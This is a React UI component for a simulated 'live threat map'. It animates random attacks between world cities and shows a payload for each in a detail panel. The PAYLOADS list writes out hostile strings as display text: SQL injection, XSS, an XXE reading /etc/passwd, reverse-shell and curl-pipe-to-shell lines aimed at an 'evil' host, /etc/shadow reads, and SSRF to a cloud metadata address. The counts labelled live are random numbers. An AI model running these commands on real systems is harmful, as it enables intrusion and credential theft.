"use client";

import { useEffect, useState, useRef } from "react";
import { motion, AnimatePresence } from "framer-motion";
import {
  Activity,
  Globe,
  Zap,
  ShieldAlert,
  Crosshair,
  Server,
  Pause,
  Play,
  X,
} from "lucide-react";
import {
  RealWorldMap,
  type MapCity,
  type MapAttack,
} from "./real-world-map";

/* ════════════════════════════════════════════════════════════════
   LiveThreatMap — uses the REAL topojson world map (continents +
   country borders). Attack arcs, city markers, detail panel, and
   legend all layered on top.
   ════════════════════════════════════════════════════════════════ */

interface Attack {
  id: number;
  from: { lat: number; lng: number; name: string; country: string; flag: string };
  to: { lat: number; lng: number; name: string; country: string; flag: string };
  type: AttackType;
  port: number;
  service: string;
  severity: "low" | "med" | "high" | "crit";
  payload: string;
  timestamp: string;
}

type AttackType =
  | "DDoS"
  | "SQL Injection"
  | "XSS"
  | "XXE"
  | "RCE"
  | "Brute Force"
  | "Port Scan"
  | "Phishing"
  | "Exploit"
  | "Malware"
  | "LFI"
  | "SSRF";

const TYPE_COLOR: Record<AttackType, string> = {
  DDoS: "#FB7185",
  "SQL Injection": "#FBBF24",
  XSS: "#A78BFA",
  XXE: "#E879F9",
  RCE: "#F43F5E",
  "Brute Force": "#FB923C",
  "Port Scan": "#22D3EE",
  Phishing: "#C084FC",
  Exploit: "#EF4444",
  Malware: "#F97316",
  LFI: "#EAB308",
  SSRF: "#8B5CF6",
};

const SEVERITY_GLOW: Record<string, number> = {
  low: 0.4,
  med: 0.65,
  high: 0.85,
  crit: 1,
};

const CITIES: Array<{
  name: string;
  country: string;
  flag: string;
  lat: number;
  lng: number;
}> = [
  { name: "Tehran", country: "Iran", flag: "🇮🇷", lat: 35.69, lng: 51.39 },
  { name: "Moscow", country: "Russia", flag: "🇷🇺", lat: 55.75, lng: 37.62 },
  { name: "Beijing", country: "China", flag: "🇨🇳", lat: 39.9, lng: 116.4 },
  { name: "Shanghai", country: "China", flag: "🇨🇳", lat: 31.23, lng: 121.47 },
  { name: "Tokyo", country: "Japan", flag: "🇯🇵", lat: 35.69, lng: 139.69 },
  { name: "Seoul", country: "S.Korea", flag: "🇰🇷", lat: 37.57, lng: 126.98 },
  { name: "New York", country: "USA", flag: "🇺🇸", lat: 40.71, lng: -74.0 },
  { name: "San Francisco", country: "USA", flag: "🇺🇸", lat: 37.77, lng: -122.41 },
  { name: "Washington", country: "USA", flag: "🇺🇸", lat: 38.9, lng: -77.04 },
  { name: "Los Angeles", country: "USA", flag: "🇺🇸", lat: 34.05, lng: -118.24 },
  { name: "Toronto", country: "Canada", flag: "🇨🇦", lat: 43.65, lng: -79.38 },
  { name: "London", country: "UK", flag: "🇬🇧", lat: 51.51, lng: -0.13 },
  { name: "Berlin", country: "Germany", flag: "🇩🇪", lat: 52.52, lng: 13.4 },
  { name: "Paris", country: "France", flag: "🇫🇷", lat: 48.85, lng: 2.35 },
  { name: "Amsterdam", country: "Netherlands", flag: "🇳🇱", lat: 52.37, lng: 4.9 },
  { name: "Madrid", country: "Spain", flag: "🇪🇸", lat: 40.42, lng: -3.7 },
  { name: "Stockholm", country: "Sweden", flag: "🇸🇪", lat: 59.33, lng: 18.07 },
  { name: "Singapore", country: "Singapore", flag: "🇸🇬", lat: 1.35, lng: 103.82 },
  { name: "Mumbai", country: "India", flag: "🇮🇳", lat: 19.08, lng: 72.88 },
  { name: "Delhi", country: "India", flag: "🇮🇳", lat: 28.61, lng: 77.21 },
  { name: "Sydney", country: "Australia", flag: "🇦🇺", lat: -33.87, lng: 151.21 },
  { name: "São Paulo", country: "Brazil", flag: "🇧🇷", lat: -23.55, lng: -46.63 },
  { name: "Buenos Aires", country: "Argentina", flag: "🇦🇷", lat: -34.61, lng: -58.39 },
  { name: "Dubai", country: "UAE", flag: "🇦🇪", lat: 25.2, lng: 55.27 },
  { name: "Istanbul", country: "Turkey", flag: "🇹🇷", lat: 41.01, lng: 28.98 },
  { name: "Cairo", country: "Egypt", flag: "🇪🇬", lat: 30.04, lng: 31.23 },
  { name: "Lagos", country: "Nigeria", flag: "🇳🇬", lat: 6.52, lng: 3.38 },
  { name: "Johannesburg", country: "S.Africa", flag: "🇿🇦", lat: -26.2, lng: 28.05 },
  { name: "Mexico City", country: "Mexico", flag: "🇲🇽", lat: 19.43, lng: -99.13 },
  { name: "Bogotá", country: "Colombia", flag: "🇨🇴", lat: 4.71, lng: -74.07 },
];

const ATTACK_TYPES = Object.keys(TYPE_COLOR) as AttackType[];

const PORT_SERVICES: Array<{ port: number; service: string }> = [
  { port: 22, service: "SSH" },
  { port: 80, service: "HTTP" },
  { port: 443, service: "HTTPS" },
  { port: 3306, service: "MySQL" },
  { port: 5432, service: "PostgreSQL" },
  { port: 6379, service: "Redis" },
  { port: 27017, service: "MongoDB" },
  { port: 8080, service: "HTTP-Proxy" },
  { port: 3389, service: "RDP" },
  { port: 21, service: "FTP" },
  { port: 25, service: "SMTP" },
  { port: 53, service: "DNS" },
  { port: 445, service: "SMB" },
  { port: 1433, service: "MSSQL" },
];

const PAYLOADS: Record<AttackType, string[]> = {
  DDoS: [
    "SYN flood · 12.4k pps",
    "UDP reflection · 8.7Gbps",
    "HTTP/2 Rapid Reset",
    "Slowloris · 4.2k conns",
  ],
  "SQL Injection": [
    "' OR '1'='1' --",
    "UNION SELECT NULL, version()",
    "'; DROP TABLE users; --",
    "1'; EXEC xp_cmdshell('dir') --",
  ],
  XSS: [
    "<script>alert(document.cookie)</script>",
    "<img src=x onerror=fetch('//evil')>",
    "javascript:eval(atob('ZXZpbA=='))",
    "<svg onload=confirm(1)>",
  ],
  XXE: [
    "<!ENTITY xxe SYSTEM 'file:///etc/passwd'>",
    "DOCTYPE foo [<!ENTITY xxe SYSTEM 'http://evil'>]",
  ],
  RCE: [
    "; cat /etc/shadow",
    "| nc -e /bin/sh 10.0.0.1 4444",
    "$(curl http://evil/x.sh|sh)",
    "`wget http://evil/x.sh -O /tmp/x`",
  ],
  "Brute Force": [
    "hydra -L users.txt -P rockyou.txt",
    "12,847 attempts/min",
    "Credential stuffing · 3.2k logins",
  ],
  "Port Scan": [
    "nmap -sS -p- target",
    "Masscan · 0.0.0.0/0 · all ports",
    " SYN scan · 65k ports",
  ],
  Phishing: [
    "paypal-login-secure.xyz",
    "account-verify.apple-id.tk",
    "office365-update.cf",
  ],
  Exploit: [
    "CVE-2024-3094 · XZ backdoor",
    "CVE-2023-44487 · HTTP/2 Reset",
    "CVE-2021-44228 · Log4Shell",
    "CVE-2024-6387 · regreSSHion",
  ],
  Malware: [
    "Emotet trojan dropper",
    "WannaCry ransomware",
    "Mimikatz credential dump",
    "Cobalt Strike beacon",
  ],
  LFI: [
    "../../../../etc/passwd",
    "/proc/self/environ",
    "php://filter/convert.base64-encode",
  ],
  SSRF: [
    "http://169.254.169.254/latest/",
    "http://localhost:6379/",
    "gopher://internal:6379/_INFO",
  ],
};

function randomAttack(): Attack {
  const fromIdx = Math.floor(Math.random() * CITIES.length);
  let toIdx = Math.floor(Math.random() * CITIES.length);
  while (toIdx === fromIdx) toIdx = Math.floor(Math.random() * CITIES.length);
  const from = CITIES[fromIdx];
  const to = CITIES[toIdx];
  const type = ATTACK_TYPES[Math.floor(Math.random() * ATTACK_TYPES.length)];
  const svc = PORT_SERVICES[Math.floor(Math.random() * PORT_SERVICES.length)];
  const payloads = PAYLOADS[type];
  const severityRoll = Math.random();
  return {
    id: Date.now() + Math.random() * 1000,
    from: { lat: from.lat, lng: from.lng, name: from.name, country: from.country, flag: from.flag },
    to: { lat: to.lat, lng: to.lng, name: to.name, country: to.country, flag: to.flag },
    type,
    port: svc.port,
    service: svc.service,
    severity:
      severityRoll > 0.75
        ? "crit"
        : severityRoll > 0.5
        ? "high"
        : severityRoll > 0.25
        ? "med"
        : "low",
    payload: payloads[Math.floor(Math.random() * payloads.length)],
    timestamp: new Date().toLocaleTimeString("en-US", { hour12: false }),
  };
}

export function LiveThreatMap() {
  const [attacks, setAttacks] = useState<Attack[]>([]);
  const [paused, setPaused] = useState(false);
  const [stats, setStats] = useState({ total: 0, blocked: 0, critCount: 0 });
  const [selected, setSelected] = useState<Attack | null>(null);
  const idRef = useRef(0);

  useEffect(() => {
    if (paused) return;
    const spawn = () => {
      const a = randomAttack();
      a.id = idRef.current++;
      setAttacks((prev) => [...prev.slice(-15), a]);
      setStats((s) => ({
        total: s.total + 1,
        blocked: s.blocked + (Math.random() > 0.18 ? 1 : 0),
        critCount: s.critCount + (a.severity === "crit" ? 1 : 0),
      }));
      if (a.severity === "crit") setSelected(a);
    };
    spawn();
    const i = setInterval(spawn, 900 + Math.random() * 600);
    return () => clearInterval(i);
  }, [paused]);

  // Build the props for the RealWorldMap
  const mapCities: MapCity[] = CITIES.map((c) => ({
    name: c.name,
    country: c.country,
    flag: c.flag,
    lat: c.lat,
    lng: c.lng,
  }));

  const mapAttacks: MapAttack[] = attacks.map((a) => ({
    id: a.id,
    from: { name: a.from.name, country: a.from.country, flag: a.from.flag, lat: a.from.lat, lng: a.from.lng },
    to: { name: a.to.name, country: a.to.country, flag: a.to.flag, lat: a.to.lat, lng: a.to.lng },
    color: TYPE_COLOR[a.type],
    severity: a.severity,
    type: a.type,
  }));

  return (
    <div className="relative h-full w-full overflow-hidden rounded-2xl border border-[var(--cipher-border)] bg-[var(--cipher-bg)]">
      {/* Background gradients */}
      <div className="pointer-events-none absolute inset-0 z-0">
        <div
          className="absolute inset-0"
          style={{
            background:
              "radial-gradient(ellipse 60% 50% at 50% 50%, rgba(34,211,238,0.06) 0%, transparent 70%)",
          }}
        />
      </div>
      <div className="cyber-grid-sm pointer-events-none absolute inset-0 z-0 opacity-30" />

      {/* Header */}
      <div className="absolute left-0 right-0 top-0 z-30 flex flex-wrap items-center justify-between gap-3 px-5 py-4">
        <div className="flex items-center gap-2">
          <Globe className="h-4 w-4 text-[var(--cipher-cyan)]" />
          <h2 className="text-sm font-bold text-white">Live Threat Map</h2>
          <span className="flex items-center gap-1.5 rounded-full bg-rose-500/10 px-2 py-0.5 text-[9px] font-mono uppercase tracking-wider text-rose-400">
            <span className="status-pulse h-1 w-1 rounded-full bg-rose-400" />
            live
          </span>
        </div>
        <div className="flex items-center gap-3 font-mono text-[10px] uppercase tracking-wider md:gap-5">
          <div className="text-[var(--cipher-muted)]">
            <span className="text-white">{stats.total}</span> attacks
          </div>
          <div className="text-[var(--cipher-muted)]">
            <span className="text-emerald-400">{stats.blocked}</span> blocked
          </div>
          <div className="hidden text-[var(--cipher-muted)] md:block">
            <span className="text-rose-400">{stats.critCount}</span> critical
          </div>
          <button
            onClick={() => setPaused((p) => !p)}
            className="flex items-center gap-1 rounded border border-[var(--cipher-border)] bg-white/5 px-2 py-1 text-[var(--cipher-muted)] transition-colors hover:text-white"
          >
            {paused ? <Play className="h-3 w-3" /> : <Pause className="h-3 w-3" />}
            {paused ? "Resume" : "Pause"}
          </button>
        </div>
      </div>

      {/* Real world map (topojson + d3-geo) */}
      <div className="absolute inset-0 z-10">
        <RealWorldMap
          cities={mapCities}
          attacks={mapAttacks}
          onAttackClick={(a) => {
            const found = attacks.find((x) => x.id === a.id);
            if (found) setSelected(found);
          }}
          selectedAttackId={selected?.id}
          showCityLabels="hover"
          showGraticule
          glow
          countryFill="rgba(34,211,238,0.06)"
          countryStroke="rgba(34,211,238,0.28)"
          countryStrokeWidth={0.5}
          cityColor="#22D3EE"
          hotCityColor="#FB7185"
        />
      </div>

      {/* Selected attack detail panel — desktop: floating card, mobile: bottom sheet */}
      <AnimatePresence>
        {selected && (
          <>
            {/* Mobile backdrop */}
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              onClick={() => setSelected(null)}
              className="absolute inset-0 z-25 bg-black/50 md:hidden"
            />

            <motion.div
              initial={{ opacity: 0, y: 30, scale: 0.95 }}
              animate={{ opacity: 1, y: 0, scale: 1 }}
              exit={{ opacity: 0, y: 30, scale: 0.95 }}
              transition={{ type: "spring", stiffness: 380, damping: 30 }}
              className="absolute bottom-14 left-2 right-2 z-30 max-h-[38%] overflow-y-auto rounded-2xl border bg-[var(--cipher-surface)]/98 backdrop-blur-2xl scroll-cipher md:bottom-16 md:left-5 md:max-h-none md:overflow-visible md:w-96"
              style={{ borderColor: `${TYPE_COLOR[selected.type]}55` }}
            >
              {/* Severity strip — left accent bar */}
              <div
                className="absolute left-0 top-0 h-full w-1"
                style={{
                  background: TYPE_COLOR[selected.type],
                  boxShadow: `0 0 12px ${TYPE_COLOR[selected.type]}`,
                }}
              />

              {/* Header */}
              <div
                className="flex items-center justify-between px-4 py-3.5"
                style={{
                  background: `linear-gradient(135deg, ${TYPE_COLOR[selected.type]}20, transparent)`,
                  borderBottom: `1px solid ${TYPE_COLOR[selected.type]}30`,
                }}
              >
                <div className="flex items-center gap-2.5">
                  <div
                    className="flex h-8 w-8 items-center justify-center rounded-lg border"
                    style={{
                      background: `${TYPE_COLOR[selected.type]}15`,
                      borderColor: `${TYPE_COLOR[selected.type]}40`,
                    }}
                  >
                    <Crosshair className="h-4 w-4" style={{ color: TYPE_COLOR[selected.type] }} />
                  </div>
                  <div>
                    <div className="text-sm font-bold text-white">{selected.type}</div>
                    <div className="font-mono text-[8px] uppercase tracking-wider text-[var(--cipher-muted)]">
                      attack vector detected
                    </div>
                  </div>
                </div>
                <div className="flex items-center gap-2">
                  <span
                    className="rounded-md border px-2 py-0.5 text-[9px] font-mono font-bold uppercase tracking-wider"
                    style={{
                      background: `${TYPE_COLOR[selected.type]}20`,
                      color: TYPE_COLOR[selected.type],
                      borderColor: `${TYPE_COLOR[selected.type]}50`,
                    }}
                  >
                    {selected.severity}
                  </span>
                  <button
                    onClick={() => setSelected(null)}
                    className="flex h-6 w-6 items-center justify-center rounded text-[var(--cipher-muted)] hover:text-white"
                    aria-label="Close"
                  >
                    <X className="h-3.5 w-3.5" />
                  </button>
                </div>
              </div>

              {/* Body */}
              <div className="space-y-3 p-4">
                {/* Source → Target */}
                <div className="flex items-stretch gap-2">
                  <div className="flex-1 rounded-lg border border-[var(--cipher-border)] bg-black/30 p-2.5">
                    <div className="mb-1 flex items-center gap-1 font-mono text-[8px] uppercase tracking-wider text-[var(--cipher-muted)]">
                      <span className="h-1 w-1 rounded-full bg-[var(--cipher-muted)]" />
                      Source
                    </div>
                    <div className="flex items-center gap-1.5 text-sm font-semibold text-white">
                      <span className="text-base">{selected.from.flag}</span>
                      {selected.from.name}
                    </div>
                    <div className="mt-0.5 font-mono text-[9px] text-[var(--cipher-muted)]">
                      {selected.from.country}
                    </div>
                  </div>

                  {/* Connection arrow */}
                  <div className="flex items-center justify-center">
                    <div
                      className="flex h-7 w-7 items-center justify-center rounded-full border"
                      style={{
                        background: `${TYPE_COLOR[selected.type]}15`,
                        borderColor: `${TYPE_COLOR[selected.type]}40`,
                      }}
                    >
                      <Zap
                        className="h-3.5 w-3.5"
                        style={{ color: TYPE_COLOR[selected.type] }}
                      />
                    </div>
                  </div>

                  <div className="flex-1 rounded-lg border border-[var(--cipher-border)] bg-black/30 p-2.5">
                    <div className="mb-1 flex items-center gap-1 font-mono text-[8px] uppercase tracking-wider text-[var(--cipher-muted)]">
                      <span
                        className="h-1 w-1 rounded-full"
                        style={{ background: TYPE_COLOR[selected.type] }}
                      />
                      Target
                    </div>
                    <div className="flex items-center gap-1.5 text-sm font-semibold text-white">
                      <span className="text-base">{selected.to.flag}</span>
                      {selected.to.name}
                    </div>
                    <div className="mt-0.5 font-mono text-[9px] text-[var(--cipher-muted)]">
                      {selected.to.country}
                    </div>
                  </div>
                </div>

                {/* Port + Service */}
                <div className="flex items-center justify-between rounded-lg border border-[var(--cipher-border)] bg-black/30 px-3 py-2.5">
                  <div className="flex items-center gap-2">
                    <Server className="h-3.5 w-3.5 text-[var(--cipher-cyan)]" />
                    <span className="font-mono text-[10px] uppercase tracking-wider text-[var(--cipher-muted)]">
                      Port / Service
                    </span>
                  </div>
                  <span className="font-mono text-xs text-white">
                    {selected.port}<span className="text-[var(--cipher-muted)]">/tcp</span> ·{" "}
                    <span className="font-semibold text-[var(--cipher-cyan)]">{selected.service}</span>
                  </span>
                </div>

                {/* Payload */}
                <div className="rounded-lg border border-[var(--cipher-border)] bg-black/40 p-3">
                  <div className="mb-1.5 flex items-center justify-between">
                    <div className="flex items-center gap-1.5 font-mono text-[9px] uppercase tracking-wider text-[var(--cipher-muted)]">
                      <ShieldAlert
                        className="h-3 w-3"
                        style={{ color: TYPE_COLOR[selected.type] }}
                      />
                      Payload
                    </div>
                    <span className="font-mono text-[8px] uppercase tracking-wider text-[var(--cipher-muted)]">
                      {selected.payload.length} bytes
                    </span>
                  </div>
                  <code
                    className="block break-all font-mono text-[10px] leading-relaxed"
                    style={{ color: TYPE_COLOR[selected.type] }}
                  >
                    {selected.payload}
                  </code>
                </div>

                {/* Footer */}
                <div className="flex items-center justify-between border-t border-[var(--cipher-border)] pt-2.5 font-mono text-[9px] uppercase tracking-wider text-[var(--cipher-muted)]">
                  <span>Detected</span>
                  <span className="tabular-nums text-white">
                    {selected.timestamp} <span className="text-[var(--cipher-violet)]">UTC</span>
                  </span>
                </div>
              </div>
            </motion.div>
          </>
        )}
      </AnimatePresence>

      {/* Legend + active vector count */}
      <div className="absolute bottom-0 left-0 right-0 z-20 flex flex-wrap items-center justify-between gap-3 border-t border-[var(--cipher-border)] bg-[var(--cipher-surface)]/80 px-5 py-3 backdrop-blur-xl">
        <div className="flex flex-wrap gap-2">
          {Object.entries(TYPE_COLOR).slice(0, 8).map(([type, color]) => (
            <button
              key={type}
              onClick={() => {
                const found = attacks.find((a) => a.type === type);
                if (found) setSelected(found);
              }}
              className="flex items-center gap-1.5 font-mono text-[9px] uppercase tracking-wider text-[var(--cipher-muted)] transition-colors hover:text-white"
            >
              <span
                className="h-1.5 w-1.5 rounded-full"
                style={{ background: color, boxShadow: `0 0 4px ${color}` }}
              />
              {type}
            </button>
          ))}
        </div>
        <div className="hidden items-center gap-2 font-mono text-[9px] uppercase tracking-wider text-[var(--cipher-muted)] md:flex">
          <Activity className="h-3 w-3 text-amber-400" />
          <span>{attacks.length} active vectors</span>
        </div>
      </div>
    </div>
  );
}
